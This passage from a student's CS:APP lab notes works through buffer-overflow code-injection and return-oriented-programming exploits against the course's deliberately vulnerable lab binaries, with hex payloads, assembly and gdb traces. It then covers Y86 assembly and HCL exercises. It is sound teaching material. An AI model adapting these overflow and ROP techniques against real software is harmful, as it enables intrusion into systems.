 11 78 dc 61 55     /* The top of current stack, which is the position of my exploit code in the current stack  */
```

3.2) Convert it to characters.

```shell
Linux> ./hex2raw < ./part_1/exploit_lv2.txt > ./part_1/exploit_lv2_raw.txt
```

3.3) Then redirect the input file to `ctarget` in `gdb`.

```shell
(gdb)start -q < ./part_1/exploit_lv2_raw.txt
```

3.4) The content in `%rsp` is `0x5561dc78`. Run the program to `getbuf`.

```assembly
00000000004017a8 <getbuf>:
  4017a8:	48 83 ec 28          	sub    $0x28,%rsp
  4017ac:	48 89 e7             	mov    %rsp,%rdi
  4017af:	e8 8c 02 00 00       	callq  401a40 <Gets>
> 4017b4:	b8 01 00 00 00       	mov    $0x1,%eax
  4017b9:	48 83 c4 28          	add    $0x28,%rsp
  4017bd:	c3                   	retq   
```

When the instruction at `0x4017b4` is going to be executed, I examine the memory in `$rsp`.  Since the machine is little-endian, I thought I should adjust the order of bytes. Whereas, after disassembling the instructions in `%rsp`, the byte code is interpreted correctly. 

```shell
(gdb) x/wx $rsp
0x5561dc78:     0xfac7c748
(gdb) x/i $rsp
   0x5561dc78:  mov    $0x59b997fa,%rdi   # It is exactly the assembly I write. 
```

To understand the byte sequences and how the machine executes them, let's examine the first byte  at the address of `%rsp`. See the following result. Apparently, the byte ordering is as same as that in my exploit byte code. Since it is a little-endian machine, the 4-byte word is displayed from the most significant byte to the least. Hence,  `fa` is not stored at `0x5561dc78`. 

```shell
(gdb) x/1xb $rsp
0x5561dc78:     0x48
(gdb) x/1xb ($rsp + 1)
0x5561dc79:     0xc7
```

3.5) Clarify the confusion in 2.2.

```assembly
00000000004017ec <touch2>:
  4017ec:	48 83 ec 08          	sub    $0x8,%rsp
  4017f0:	89 fa                	mov    %edi,%edx
  4017f2:	c7 05 e0 2c 20 00 02 	movl   $0x2,0x202ce0(%rip)        # 6044dc <vlevel>
  4017f9:	00 00 00 
  4017fc:	3b 3d e2 2c 20 00    	cmp    0x202ce2(%rip),%edi        # 6044e4 <cookie>
> 401802:	75 20                	jne    401824 <touch2+0x38>
  401804:	be e8 30 40 00       	mov    $0x4030e8,%esi
  
#######
(gdb) x/wx ($rip + 0x202ce2)
0x6044e4 <cookie>:      0x59b997fa
```

When the instruction at `0x401802` is being executed, the content in `0x202ce2(%rip)` is `$0x59b997fa`, my cookie. `%rip` as the PC is constantly changed. 

Ah ! At last, the solution is valid. Great !

##### Phase 3 (Level 3 touch3)

**Tips:**

> 1. `sprintf(char *s, const char *format, ...)` writes the output into the string "s". 
> 2. Note that in x86-64 machine, each instruction of  `push` or `put` increase or decrease 8 bytes. See `bytes_per_push.c` in practice problem 4.6. 

**Question:** 
"Phase 3 also involves a code injection attack, but passing a string as argument. "

What does this phase ask us to do?

1. Inject code as an input string of `ctarget` and let `getbuf` transfer control to my exploit code.

2. In my exploit code, transfer control to `touch3` and then pass my cookie as string to it. 

   Note that the cookie `0x59b997fa` should be a string without the hexadecimal prefix, namely `59b997fa` should be in a string format. We can find the byte representation of it in ASCII. 

   Don't forget the byte ordering; it is little endian. And don't forget the terminal `'\0'`

   Attention should be paid is that it is different from that converting hexadecimal digits to characters with `hex2raw`. We should treat each digit of `59b997fa\0` as a character and then find the byte representation, namely the hexadecimal value of them in the ASCII table. Then our exploit code should consist of these hexadecimal numbers and some instructions. After that, use `hex2raw`  to convert it to an input string. 

   Why do we have to use the byte representation of the cookie `59b997fa\0`?

   Because we can't combine a string(`59b997fa\0`) and byte code. Recall that a string in memory is represented by the address of its first character and is terminated by a `\0`. 

***Analyses***

1) Put my cookie as string on the top of the stack of `getbuf` for now. It might be corrupted by `hexmatch` or `strncmp` later, but I will move it to a proper place. 

1.1) Find the the sequence of bytes of my cookie, `59b997fa\0` , as a string in the ASCII table.

```txt
59b997fa\0  :  35 39 62 39 39 37 66 61 00
```

2) Create the exploit byte code.

2.1) Write my exploit assembly code. 

N.B. `%rsp: $0x5561dc78` is the address of the stack top of `getbuf`. 

```assembly
# assem_lv3.s
# Hand-generated assembly code of the level 3 of part 1.
# The address is (%rsp: $0x5561dc78) where I will put the address of 
# my cooike as a string here for now. 
mov $0x5561dc78, %rdi   # Pass the address of my string as the first argument
pushq $0x4018fa   # Push the address of touch3.   
retq
```

2.2) Generate the byte code.

```shell
gcc -c assem_lv3.s
objdump -d assem_lv3.o > assem_lv3.d	
```

```assembly
  1
  2 assem_lv3.o:     file format elf64-x86-64
  3
  4
  5 Disassembly of section .text:
  6
  7 0000000000000000 <.text>:
  8    0:   48 c7 c7 78 dc 61 55    mov    $0x5561dc78,%rdi
  9    7:   68 fa 18 40 00          pushq  $0x4018fa
 10    c:   c3                      retq
```

2.3) The copy the byte code and the byte sequence of my cookie to my exploit code. 

```assembly
  /* The byte sequence of my cookie as a string. There is a terminal '\0' after '61'. */
  1 35 39 62 39     /* The address is %rsp: $0x5561dc78. The string starts.  */
  2 39 37 66 61
  3 00 00 00 00		/* This line starts at 0x5561dc80. */
  4 48 c7 c7 78     /* The byte code of my exploit assembly starting at 0x5561dc84  */
  5 dc 61 55 68
  6 fa 18 40 00
  7 c3 00 00 00
  8 00 00 00 00
  9 00 00 00 00
 10 00 00 00 00
 11 84 dc 61 55     
```

Note that my exploit starts at the 4th line, namely `0x12(%rsp)` which is `0x5561dc8a`(Wrong!!) .  It is NOT the hexadecimal `0x12`, but the decimal `12` which is `0xc` in hexadecimal format. Since `0x5561dc78 + 0xc=0x5561dc84`, therefore, the last line is `84 dc 61 55` where the `getbuf` will transfer control to. 

2.4) Convert the byte code to input string.

```shell
Linux> ./hex2raw < ./part_1/exploit_lv3.txt > ./part_1/exploit_lv3_raw.txt
```

2.5)  Then redirect the input in gdb.

```shell
(gdb)start -q < ./part_1/exploit_lv2_raw.txt
```

My exploit transfers control to the `touch3`, but it doesn't satisfy the `hexmatch` and leads to that the `else`  branch is executed. "Misfire"!. The solution is wrong! Let's find out. 

3) After rereading the C code of `hextmatch`, I run `gdb` and let it step into `hexmactch` to examine the arguments of `stncmp`. 

```assembly
000000000040184c <hexmatch>:
  40184c:	41 54                	push   %r12
  40184e:	55                   	push   %rbp
  40184f:	53                   	push   %rbx
  401850:	48 83 c4 80          	add    $0xffffffffffffff80,%rsp  # add $-128, %rsp
  401854:	41 89 fc             	mov    %edi,%r12d
  401857:	48 89 f5             	mov    %rsi,%rbp
  40185a:	64 48 8b 04 25 28 00 	mov    %fs:0x28,%rax
  #... 
  4018c4:	ba 09 00 00 00       	mov    $0x9,%edx
  4018c9:	48 89 de             	mov    %rbx,%rsi
  4018cc:	48 89 ef             	mov    %rbp,%rdi
> 4018cf:	e8 cc f3 ff ff       	callq  400ca0 <strncmp@plt>
  # ...
```

3.1) I find that the first argument `%rdi`  of the `strncmp`is an empty string. What's wrong ? 

3.1.1) It is `sval` which is my input cookie. This `%rdi` is from the `%rsi` of the arguments of `hexmatch`. 

One thing I didn't notice is that the stack after `getbuf` is reset, therefore, I should pay attention to whether my exploit is contaminated or not. Another thing I didn't realised is that each `push` or `pop` increases or decreases 8 bytes in a x86-64 machine. 

Rerun the program to the beginning of `hexmatch`.

```assembly
00000000004018fa <touch3>:
  4018fa:	53                   	push   %rbx
  4018fb:	48 89 fb             	mov    %rdi,%rbx  # %rbx is reused in "hexmatch"
  4018fe:	c7 05 d4 2b 20 00 03 	movl   $0x3,0x202bd4(%rip)        # 6044dc <vlevel>
  401905:	00 00 00 
  401908:	48 89 fe             	mov    %rdi,%rsi
  40190b:	8b 3d d3 2b 20 00    	mov    0x202bd3(%rip),%edi        # 6044e4 <cookie>
  401911:	e8 36 ff ff ff       	callq  40184c <hexmatch>
  # ...

000000000040184c <hexmatch>:
  40184c:	41 54                	push   %r12
  40184e:	55                   	push   %rbp
  # This %rbx is from %rdi in "touch3". It is the cookie in hex: 0x59b997fa.
> 40184f:	53                   	push   %rbx	 
  401850:	48 83 c4 80          	add    $0xffffffffffffff80,%rsp  # add $-128, %rsp
  401854:	41 89 fc             	mov    %edi,%r12d
  401857:	48 89 f5             	mov    %rsi,%rbp
  40185a:	64 48 8b 04 25 28 00 	mov    %fs:0x28,%rax
  401863:	48 89 44 24 78       	mov    %rax,0x78(%rsp)
  401868:	31 c0                	xor    %eax,%eax
  # ...
```

3.1.2) Then `(gdb)display  /s $rsi` and `display /x $rsp` to monitor when it is corrupted. Note that each instruction of `push` decrease the stack to lower address. After executing  the instruction at `0x40184f`, my input cookie string is contaminated. The reason is that `%rbx` is pushed to the stack; its value is `0x5561dc78` which is passed from `touch3`.  We can see that the character after `fa` is `x` in `"59b997fax\334aU"` and `'x'` is exactly represented by `0x78`.  Got it! 

```shell
(gdb) nexti
0x000000000040184f      62      in visible.c
3: /x $rsp = 0x5561dc88
1: x/s $rsi  0x5561dc78:        "59b997fa"
(gdb)
0x0000000000401850      62      in visible.c
3: /x $rsp = 0x5561dc80
1: x/s $rsi  0x5561dc78:        "59b997fax\334aU"
# Examine the first byte at 0x5561dc80; it is 0x78. N.B.it is a little-endian machine. 
(gdb) x/1bx $rsp
0x5561dc80:     0x78
```

3.1.3) Currently, the content in `%rsp`  is `0x5561dc00` and that in `%rbp` is `0x5561dc78` when the instruction at `0x401857` is being executed. 

```shell
(gdb) print /x $rsp
$10 = 0x5561dc00
(gdb) print /x $rbp
$11 = 0x5561dc78
(gdb) x/s $rbp
0x5561dc78:     "59b997fax\334aU"
```

After the following instruction, the string at `(%rbp) 0x5561dc78` becomes empty `""`. The value of the stack canary in `%rax`, of which the value is passed from `%fs:0x28`,  overwrites it. 

```assembly
40185a:	64 48 8b 04 25 28 00 	mov    %fs:0x28,%rax
401863:	48 89 44 24 78       	mov    %rax,0x78(%rsp)   # 0x5561dc00 + 0x78 = 0x5561dc78
```

Unfortunately, every byte of my exploit code is overwritten by now. I have to move them to another place to prevent them from being replaced. My cookie in the string format should not be replaced at least. Thus, I have to move them to a proper position. 

4) Relocate my exploit code. 

4.1) Here is the modified assembly code. 

4.1.1) First edition of my modified assembly. 

```assembly
1 # Hand-generated assembly code of the level 3 of part 1.
2 # Relocate my exploit code not to be replaced by code in "hexmatch".
3 subq $0x18, $rsp         # 0x5561dc78 - 0x18 = 0x5561dc60
4 pushq $0x0               # push the ternimal '\0' to the stack. It is at 0x5561dc60.
5 pushq $0x3539623939376661   # The byte sequecne of  0x59b997fa. It is at 0x5561dc58.
6 mov $0x5561dc58, %rdi   # Move the address of the string of my cookie to the first argument, %rdi.
7 pushq $0x4018fa         # Push the address of touch3 to the top of the current stack.
8 retq
```

There are something wrong in the first edition of code above. 

1. The assembly code above is wrong! Note `$rsp` should have a prefix of `%rsp`, it is not in `gdb` !!
2. The x86-64 instruction set doesn't support an 64-bit immediate as an operand of `push`. Hence, the instruction at line 5 is wrong. Instead, `movabs` can move such a long immediate to a register and we can use `push` to push the register to a stack. 

4.1.2) The second edition: 

```assembly
1 # Hand-generated assembly code of the level 3 of part 1.
2 # Relocate my exploit code not to be replaced by code in "hexmatch".
3 sub $0x18, %rsp             # 0x5561dc78 - 0x18 = 0x5561dc60
4 pushq $0                    # push the ternimal '\0' to the stack. It is at 0x5561dc60.
5 movabsq $0x3539623939376661, %rax
6 pushq %rax              # The byte sequecne of  0x59b997fa. It is at 0x5561dc58.
7 mov $0x5561dc58, %rdi   # Move the address of the string of my cookie to the first argument, %rdi.
8 pushq $0x4018fa         # Push the address of touch3 to the top of the current stack.
9 retq
```

Here is my exploit code which consists of the byte code for the instructions of the assembly code above. 

```assembly
  1 48 83 ec 18             /* sub    $0x18,%rsp */
  2 6a 00                   /* pushq  $0x0 */
  3 48 b8 61 66 37 39 39    /* movabs $0x3539623939376661,%rax */
  4 62 39 35
  5 50                      /* push   %rax */  /* The address is 0x5561dc88 */
  6 48 c7 c7 58 dc 61 55    /* mov    $0x5561dc58,%rdi */
  7 68 fa 18 40 00          /* pushq  $0x4018fa */
  8 c3                      /* retq   */ /* My exploit code are 40 bytes in total.  */
  9 00 00
 10 00 00 00 00
 11 00 00 00 00
 12 78 dc 61 55             /* The top of current stack where my exploit code is.  */
```

Whereas, there is a "Segmentation fault" when the instruction at lie 6 is being executed. Apparently, `%rax` which holds a 64-bit immediate can't be pushed to the stack. 

```shell
(gdb)
Program received signal SIGSEGV, Segmentation fault.
0x000000005561dc88 in ?? ()
```

When examining the next instruction in PC, it is corrupted. 

```shell
(gdb) x/i $pc
=> 0x5561dc88:  add    %al,(%rax)
(gdb) x/6i $rsp    
=> 0x5561dc88:  add    %al,(%rax)   # all the instructions are corrupted.
   0x5561dc8a:  add    %al,(%rax)
   0x5561dc8c:  add    %al,(%rax)
   0x5561dc8e:  add    %al,(%rax)
   0x5561dc90:  pushq  $0x4018fa
   0x5561dc95:  retq
```

To be find out the cause. 

5) N.B. I solve the problem after referencing the solution for this phase from [Ke Changxin](https://github.com/kcxain/CSAPP-Lab). 

Since the stack of `test` is far away from `hexmatch`, it is reasonable to put my cookie there. 

5.1) Find out the address of the top of the stack of `test`.

```shell
# In test, print the content of %rsp.
(gdb) print /x $rsp
$4 = 0x5561dca8
```

The structure of the `test`'s stack is like this(8 bytes each row): 

![1774996204457](assets/1774996204457.png)

5.2) Rewrite my assembly and generate the byte code of it.

```assembly
1 # Hand-generated assembly code of the level 3 of part 1.
2
3 mov $0x5561dca8, %rdi   # Inject my cookie string on the top of the stack of "test". Then move it to the first argument: %rdi.
4 pushq $0x4018fa         # Push the address of touch3 to the top of the current stack.
5 retq
```

The byte code: 

```assembly
  7 0000000000000000 <.text>:
  8    0:   48 c7 c7 a8 dc 61 55    mov    $0x5561dca8,%rdi
  9    7:   68 fa 18 40 00          pushq  $0x4018fa
 10    c:   c3                      retq
```

Copy the byte code the to my exploit code. 

```assembly
1 48 c7 c7 a8 dc 61 55 68
2 fa 18 40 00 c3 00 00 00
3 00 00 00 00 00 00 00 00
4 00 00 00 00 00 00 00 00
5 00 00 00 00 00 00 00 00
6 78 dc 61 55 00 00 00 00     /* 0x5561dca0: The return address of "getbuf" is stored here, which is exactly the address of the next line on the stack of "test".   */
7 35 39 62 39 39 37 66 61     /* The top of "test"'s stack, where byte representation of my cookie (0x59b997fa) is stored.  The address of this line is 0x5561dca0*/
8 00 00 00 00 00 00 00 00     /* Don't forget the terminal '\0'.  */
```

Then convert it to raw file. 

```shell
Linux> ./hex2raw < ./part_1/exploit_lv3_optimised2.txt > ./part_1/exploit_lv3_optimised2_raw.txt
```

Finally, the problem is tackled. 

6) Analyses.  

In conclusion, when we want to corrupt a stack in a program, it is better to store our exploit code at higher address like that in this phase in the stack of `test`. After rereading the assembly code of `getbuf`, I find that the stack is reset at `0x4017b9`, so that my exploit code is prone to be overwritten by `touch3` and `hexmatch` because my exploit code is stored between `0x0(%rsp)` and `-0x28(%rsp)` in the stack of `getbuf`. 

```assembly
00000000004017a8 <getbuf>:
  4017a8:	48 83 ec 28          	sub    $0x28,%rsp
  4017ac:	48 89 e7             	mov    %rsp,%rdi
  4017af:	e8 8c 02 00 00       	callq  401a40 <Gets>
  4017b4:	b8 01 00 00 00       	mov    $0x1,%eax
  4017b9:	48 83 c4 28          	add    $0x28,%rsp	# The stack is reset.
  4017bd:	c3                   	retq   			# Then it returns to my exploit code.
```

#### Part II: Return-Oriented Programming 

##### Phase 4 (Level 2 touch2)

(1) What is the task in phase 4 ? 

The task is to repeat the same attack in phase 2, but the address of exploit code is unpredictable since the address of the stack is random each time the program runs. What is worse is that the memory on the stack is marked as non-executable; we can't have our exploited code executed even if we know the address. 

(2) How to do the lab in phase 4 ?

2.1) We should find out gadgets demarcated by `start_farm` and `mid_farm`. Note that the starting addresses of gadgets is not the beginning of functions, but are the address of the excerpt of the byte code. 

2.2) It is advised that we can use just two gadgets. How to combine them to help us to call `touch2`? 

First of all, let `getbuf` return to the first gadgets. I have tested with `start_farm.` successfully.

```assembly
1 00 00 00 00 00 00 00 00
2 00 00 00 00 00 00 00 00
3 00 00 00 00 00 00 00 00
4 00 00 00 00 00 00 00 00
5 00 00 00 00 00 00 00 00
6 94 19 40 00 00 00 00 00     /* The address of "start_farm", for testing. Address: 0x5561dca0   */
7 								/* Address: 0x5561dca8 on the stack of "test". */
8 								/* Address: 0x5561dcb0 on the stack of "test". */
```

Secondly, since each gadget ends with `c3 (retq)`, we can continue corrupting the stack with the address of the second gadget, namely input the starting address of it to `0x5561dca8 `(Line 7). When the second `c3 (retq)` executes, the processor will transfer control to the second gadget. 

Finally, input the address of `touch3` to `0x5561dcb0`(line 8) so the second gadget will transfer control to it. 

2.3) Let's try it. 

To test whether the above approaches work or not, I make use of two gadgets. Note they are not the correct ones. 

```assembly
1 00 00 00 00 00 00 00 00
2 00 00 00 00 00 00 00 00
3 00 00 00 00 00 00 00 00
4 00 00 00 00 00 00 00 00
5 00 00 00 00 00 00 00 00
6 9d 19 40 00 00 00 00 00     /* To Test. The address of the first gadget, which is in "getval_142."   */
7 a2 19 40 00 00 00 00 00     /* To Test. The address of the second gadget. It is in "adval_273."   */
8 ec 17 40 00 00 00 00 00     /* The address of touch2.  */
```

At last, the program transfer control to `touch2`. Currently and of course, the argument is not correct in the test. 

2.4) Now it is time to find out gadgets we need. 

2.4.1) There is only one argument in `touch2(val)` , therefore, we should look for an instruction which has the destination register of `%rdi`, which is the firs argument by convention. 

We have tested one in 2.3, which is `movq %rax, %rdi (48 89 c7)` in `adval_273`. Let's use it for now. 

2.4.2) What we should do next is to move the cookie to `%rax`. After reading the assembly code of gadgets farms demarcated by `start_farm` and `mid_farm`, I realise that it is extremely difficult to find a gadget using the cookie ,`0x59b997fa`, as its source operand. Can it be popped to `$rax` ? Yes. 

`popq %rax` is encoded as `58`. Let's search for a gadget which is`58` followed by `c3`. There is one, `58 90 c3` in `adval_219`; `90` encodes `nop` so it can be ignored. 

```assembly
 927 00000000004019a7 <addval_219>:
 928   4019a7:   8d 87 51 73 58 90       lea    -0x6fa78caf(%rdi),%eax
 929   4019ad:   c3
```

The address starts at `58` is `0x4019ab`. 

2.4.3) Creating my exploit code.

Step 1: `getbuf` transfers control to the first gadget, which is  at `0x4019ab`. It should be on the top of the stack of `test`.

Step 2: Since instruction in the first gadget is `popq`, the content on the top of the stack should currently be the cookie, which should be on the next higher row of the address of the first gadget.

Step 3: The second gadget moves `%rax` to `rdx`. Its address should be on the third higher row. 

Step 4: Transfer control to `touch2`, therefore, its address should be on the fourth higher row.

Great ! It is correct. 

##### Phase 5 (Level 3 touch3)

This phase involves multiple gadget farms. To be continued. 

### 4) Arch Lab

>  CSAPP2e

Tips:

1) Use `andl %ecx, %ecx` to test whether the value is 0 or not. Don't use `xorl %ecx, %ecx` because it sets the register to 0. 

2) Y86 operations, `OPL`, can't operate immediate and only can be applied on registers. 

```assembly
andl $4, %esp	# Wrong!
```



##### Part A: 

What does this part require us to do? 

Write Y86 programs in `.../sim/misc`, namely Y86 assembly code such as `sum.ys`, to implement the functions in `examples.c`. 

How to do it?

1) In `sim/misc`, write a Y86 assembly code, such as `sum.ys`, by imitating that in Figure 4.7.

2) Compile it with the YAS assembler by `make sum.yo `. This command will locate `sum.ys` with the suffix of `.ys`  automatically and assemble it. In fact,  it is `./yas  sum.ys` that is executed. 

3) Then we can test the `sum.yo` with SEQ simulator:  `./seq/ssim`.

###### (1) sum.ys  

Iteratively sum linked list elements. 

The C code of the linked list and the function, `sum_list`,  is as follows: 

```c
/* linked list element */
typedef struct ELE {
	int val;
	struct ELE *next;
} *list_ptr;

/* sum_list - Sum the elements of a linked list */
int sum_list(list_ptr ls) {
	int val = 0;
	while (ls) {
		val += ls->val; 
        ls = ls->next;
	}
	return val;
}
```

We should use the linked list as shown in the Y86 assembly code.

```assembly
# Sample linked list
.align 4
ele1:
    .long 0x00a
    .long ele2
ele2:
    .long 0x0b0
    .long ele3
ele3:
    .long 0xc00
    .long 0
```

1.1) Here is the first question: how to deference another structure in a structure? 

Use pointer arithmetic. As an illustration, if we use `0x4(%esp)` to deference `struct ELE ele1 = {0x00a, xxx}` and `0x4(%esp)` also points to the first element: `val`, we use `0x8(%esp)` to deference `ele2`, because the length of each element is 4 bytes. 

The reason is that all the addresses of arrays, structures, and other data in Y86 are chunks of 4-byte binary digits. We can do arithmetic for them. Furthermore, since they are all aligned by 4 bytes, it is easy to iterate elements in heterogeneous data structures. 

1.2) Let's start writing a Y86 assembly code for `sum_list`.

1.2.1) Initiate the stack and the linked list, which is implemented by structures.

`misc/sum.ys`

```assembly
  1         .pos 0
  2 init:   irmovl Stack, %esp  # Set up stack pointer.
  3         irmovl Stack, %ebp  # Set up base pointer.
  4         call Main
  5         halt
  6
  7     # Sample linked list. The linked list of 3 elements.
  8     .align 4
  9     ele1:
 10             .long 0x00a
 11             .long ele2
 12     ele2:
 13             .long 0x0b0
 14             .long ele3
 15     ele3:
 16             .long 0xc00
 17             .long 0
 18
 19     Main:   pushl %ebp  # Save the base pointer
 20             rrmovl %esp, %ebp   # Set the base pointer of the function: Main. Now the stack pointer and the base pointer of "Main" is at 0x100.
 21             irmovl

 28         .pos 0x100
 29 Stack:
```

Assemble it with `make sum.yo`  to generate the following Y86 object code. 

`sum.yo: `

```assembly
  1   0x000:              |         .pos 0
  2   0x000: 30f400010000 | init:   irmovl Stack, %esp
  3   0x006: 30f500010000 |         irmovl Stack, %ebp
  4                       |
  5   0x00c:              |     .align 4
  6   0x00c:              |     ele1:
  7   0x00c: 0a000000     |             .long 0x00a
  8   0x010: 14000000     |             .long ele2
  9   0x014:              |     ele2:
 10   0x014: b0000000     |             .long 0x0b0
 11   0x018: 1c000000     |             .long ele3
 12   0x01c:              |     ele3:
 13   0x01c: 000c0000     |             .long 0xc00
 14   0x020: 00000000     |             .long 0
 15                       |
 16   0x100:              |         .pos 0x100
 17   0x100:              | Stack:
```

As can be seen, from the address of `0x00c` to `0x20`, a linked list have been generated from the assembly code. 

1.2.2) Write assembly code for`Main` and `Sum`

```assembly
		.pos 0
init:	irmovl Stack, %esp	# Set up stack pointer.
		irmovl Stack, %ebp	# Set up base pointer.
		call Main
		halt

	# The linked list of 3 elements.
	.align 4
	ele1: 
			.long 0x00a
			.long ele2
	ele2: 
			.long 0x0b0
			.long ele3
	ele3: 
			.long 0xc00
			.long 0

	Main:	pushl %ebp	# Save the base pointer
			rrmovl %esp, %ebp	# Set the base pointer of the function: Main. Now the stack pointer and the base pointer of "Main" is at 0x100.
			irmovl ele1, %edx	# Move the linked list to %edx.
			pushl %edx			# Push the linked list.
			call Sum			# Note there is an implicit "push" after "call", therefore the stack will decrease by 4.
			rrmovl %ebp, %esp
			popl %ebp			# Reset the stack
			ret


	Sum:	pushl %ebp			# Save the caller's frame pointer
			rrmovl %esp, %ebp	
			xorl %eax, %eax			# val = 0
32.         mrmovl 0x8(%ebp), %ecx		# get *list_ptr
			# add test before loop. (I forgot before.)
			andl %ecx, %ecx
			je End

	Loop:	mrmovl (%ecx), %esi		# get ls->val
			addl %esi, %eax			# val += ls->val
			mrmovl 0x4(%ecx), %edx	# get the pointer of the next element.
			rrmovl %edx, %ecx
			andl %ecx, %ecx			# test if the next is 0
			jne Loop				# If it is NOT 0, keep on looping
	
	End:	rrmovl %ebp, %esp
			popl %ebp
			ret

		.pos 0x100
Stack:

```

Note that in line 32 it is to move `0x8(%ebp)`  where the address of the linked list is stored, not `0x4(%ebp)`, because there is an implicit pushing for the address of the following instruction after `call Sum`. Thus, when a new stack is established for `sum`, the offset from the 

1.2.3) Then generate an object model of `sum.ys` by `make sum.yo`, note that the suffix is `.yo`, not `.ys`. 

```shell
# Be sure to make the whole project before testing "sum.yo".
# In "sim"
cd sim
make clean
make

# Then test "sum.yo" in "sim/misc", 
make sum.yo
```

Run it in the SEQ simulator to test it. 

```shell
# In `sim/seq`, 
./ssim -t -g ../misc/sum.yo		# GUI mode
./ssim -t ../misc/sum.yo		# TTY mode
```

The content in `%eax` is `0xcba`, therefore, my Y86 assembly code is correct. 

###### (2) rum.ys

The C code of `rsum_list`: 

```c
/* rsum_list - Recursive version of sum_list */
int rsum_list(list_ptr ls)
{
    if (!ls)
		return 0;
    else {
        int val = ls->val;
        int rest = rsum_list(ls->next);
        return val + rest;
    }
}
```

2.1) My Y86 code is as follows(wrong): 

```assembly
			.pos 0
init:		irmovl Stack, %esp	# Set up stack pointer
			irmovl Stack, %ebp	# Set up base pointer
			call Main
			halt
		
	# A linked list of 3 elements.
	.align 4
	ele1:	
			.long 0x00a
			.long ele2
	ele2:	
			.long 0x0b0
			.long ele3

	ele3:	.long 0xc00
			.long 0

	Main:	pushl %ebp
			rrmovl %esp, %ebp
			irmovl ele1, %ebx
			pushl %ebx				# Store the argument and then pass it to Rsum.
			call Rsum
			rrmovl %ebp, %esp
			popl %ebp
			ret

	Rsum:	pushl %ebp
			rrmovl %esp, %ebp
			pushl %ebx				# Save the callee save register. 
			irmovl $4, %edi
			subl %edi, %esp
			mrmovl 0x8(%ebp), %ebx	# Get the argument "list_ptr ls", which is a pointer.
			mrmovl (%ebx), %ecx		# Get the ls->val
			irmovl $0, %eax			# Initialise the value to 0.
			mrmovl 0x4(%ebx), %esi	# get ls->next.
			rrmovl %esi, %ebx
			andl %ebx, %ebx			# If next is 0, the target is taken. 
			je End 
			rmmovl %ebx, (%esp)		# Store ls-next at the top of the stack. Since it is a recursive function, we should write instruction to pass an argument.
42.         rrmovl %ecx, %eax
			call Rsum
			addl %ecx, %eax

	End:	irmovl $4, %edi
			addl %edi, %esp 
			popl %ebx
			popl %ebp
			ret
			
		.pos 0x100
Stack: 
```

This Y86 assembly code is wrong because the value in the register `%eax` is `0x1800`(= `0xc00 + 0xc00`). Apparently, the `%eax`, which should have stored the sum of called recursive functions, is modified every time. 

So I replace the code in line 42 with the following code: 

```assembly
42. mrmovl (%ebx), %ecx
```

The result in `%eax` is `0xcb0` now, it is not correct but close. I should find out why `0x00a` is not added. 

To be analysed. 

The correct assembly code is as follows: 

```assembly
			.pos 0
init:		irmovl Stack, %esp	# Set up stack pointer
			irmovl Stack, %ebp	# Set up base pointer
			call Main
			halt
		
	# A linked list of 3 elements.
	.align 4
	ele1:	
			.long 0x00a
			.long ele2
	ele2:	
			.long 0x0b0
			.long ele3

	ele3:	.long 0xc00
			.long 0

	Main:	pushl %ebp
			rrmovl %esp, %ebp
			irmovl ele1, %edi
			pushl %edi				# Store the argument and then pass it to Rsum.
			call Rsum
			rrmovl %ebp, %esp
			popl %ebp
			ret

	Rsum:	pushl %ebp
			rrmovl %esp, %ebp
			mrmovl 0x8(%ebp), %edi	# Get the argument "list_ptr ls", which is a pointer.
			andl %edi, %edi
			je return_zero			# if (!ls) return 0

			mrmovl (%edi), %ebx
			pushl %ebx				# push ls->val
			
			mrmovl 0x4(%edi), %edi 	# get ls->next.
			pushl %edi				# Store ls-next at the top of the stack. Since it is a recursive function, we should write instruction to pass an argument.
			call Rsum
			popl %edi				# When the last recursive function returns, the argument is on the top of the stack and it is should be popped out.
			popl %ebx
			addl %ebx, %eax
			jmp End

	return_zero: xorl %eax, %eax

	End:	rrmovl %ebp, %esp
			popl %ebp
			ret

		.pos 0x100
Stack: 
```

###### (3) copy.ys

1) `0x00a ^ 0x0b0 ^ 0xc00 = 0xcba`. Hence, the return value in `%eax` should be `0xcba`. 

2) The length of the array is 3.

3) Before the loop, a test should be applied to check if the `len` is 0. I forgot to add it in the  loop of`sum.ys`. 

```assembly
		.pos 0
init:	irmovl Stack, %esp	# Set up stack pointer
		irmovl Stack, %ebp	# Set up base pointer
		call Main
		halt

		.align 4
	# Source block
	src:	.long 0x00a
			.long 0x0b0
			.long 0xc00

	# Destination block
	dest:	.long 0x111
			.long 0x222
			.long 0x333


	Main:	pushl %ebp	
			rrmovl %esp, %ebp
			irmovl $3, %edi		# The length is 3.
			pushl %edi
			irmovl dest, %esi
			pushl %esi
			irmovl src, %ebx
			pushl %ebx
			call copy_block
			rrmovl %ebp, %esp
			popl %ebp
			ret

	copy_block:		pushl %ebp
			rrmovl %esp, %ebp

			mrmovl 0x8(%ebp), %ebx		# Get src
			mrmovl 0xc(%ebp), %esi		# Get dest
			mrmovl 0x10(%ebp), %edi		# Get len

			irmovl $0, %eax		# result = 0
			andl %edi, %edi		# First of all, set condition codes and then test if it is 0.
			je	End						
			
	Loop:	mrmovl (%ebx), %ecx
			rmmovl %ecx, (%esi)
			xorl %ecx, %eax

			irmovl $4, %edx
			addl %edx, %ebx		# src++
			addl %edx, %esi		# dest++

			irmovl $1, %edx
			subl %edx, %edi		# len--
			andl %edi, %edi	
			jg Loop

	End:	rrmovl %ebp, %esp
			popl %ebp
			ret

# The stack starts here and grows to lower addresses
		.pos 0x100
Stack: 

```



##### Part B

**What is the task of this part?**

1) The SEQ processor doesn't implement `iddl` or `leave`, so this task asks us to do it. 

`iaddl` adds a constant value to a register directly. 

`leave` is equivalent to: 

```assembly
rrmovl %ebp, %esp
popl %ebp
```

2) SEQ processor consists of 6 stages and can't compute `iaddl` or `leave` now. What we need to do is to add HCL code in these stages in `seq-full.hcl` to support these two new instructions. 

**How to do it?**

###### **(1) iaddl**

1) An example: `iaddl $1, %eax`

For `iaddl`, we should refer to the descriptions of `OPL` and `irmovl` in Figure 4.18 and the outline of  the Hardware structure of SEQ in Figure 4.23. 

2) We can know that `iaddl` is interpreted to `c0` in problem 4.48 and it has been added after `POPL` in `seq-full.hcl`, therefore, we don't have to do it. Presumably, the instruction is encoded as `c0` since `POPL` is `b0`.  It is not allowed to modify "Symbolic representation of Y86 Instruction Codes". 

```txt
C 0 F rB 0 0 0 0	// All numeric values are shown in hexadecimal. 
```

The`IIADDL 'I_IADDL'`  has been already added to "Symbolic representation of Y86 Instruction Codes". See "Figure 4.26 Constant Values Used in HCL Descriptions". 

```hcl
# sim/seq-full.hcl
 41 # Instruction code for iaddl instruction
